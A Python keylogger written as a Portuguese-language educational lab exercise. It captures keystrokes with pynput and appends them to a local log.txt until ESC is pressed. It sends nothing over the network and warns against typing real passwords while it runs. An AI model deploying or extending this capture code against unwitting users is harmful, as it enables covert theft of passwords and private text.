"""
Keylogger SIMULADO para o laboratorio da DIO.

Grava as teclas em log.txt, nesta mesma pasta, enquanto o script estiver
aberto. Nao envia dados para lugar nenhum. Pressione ESC para encerrar.

Execute apenas na sua maquina, digitando texto de teste de proposito.
Nao deixe este processo rodando enquanto usa senhas reais.
"""

from pathlib import Path

from pynput import keyboard

PASTA = Path(__file__).resolve().parent
ARQUIVO_LOG = PASTA / "log.txt"

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.alt_gr,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
    keyboard.Key.cmd_l,
    keyboard.Key.cmd_r,
}


def registrar(texto: str) -> None:
    with ARQUIVO_LOG.open("a", encoding="utf-8") as arquivo:
        arquivo.write(texto)


def descrever(tecla) -> str | None:
    try:
        return tecla.char
    except AttributeError:
        if tecla == keyboard.Key.space:
            return " "
        if tecla == keyboard.Key.enter:
            return "\n"
        if tecla == keyboard.Key.tab:
            return "\t"
        if tecla == keyboard.Key.backspace:
            return "[BACKSPACE]"
        if tecla == keyboard.Key.esc:
            return "[ESC]"
        if tecla in IGNORAR:
            return None
        return f"[{tecla}]"


def on_press(tecla) -> bool | None:
    texto = descrever(tecla)
    if texto:
        registrar(texto)
    if tecla == keyboard.Key.esc:
        registrar("\n--- captura encerrada (ESC) ---\n")
        print("Captura encerrada. Veja log.txt")
        return False
    return None


def main() -> None:
    print("LABORATORIO EDUCACIONAL — keylogger local")
    print(f"As teclas serao gravadas em: {ARQUIVO_LOG}")
    print("Digite um texto de teste. Pressione ESC para parar.")
    print("Nada e enviado pela rede nesta versao.")
    registrar("\n--- nova captura local ---\n")
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()


if __name__ == "__main__":
    main()
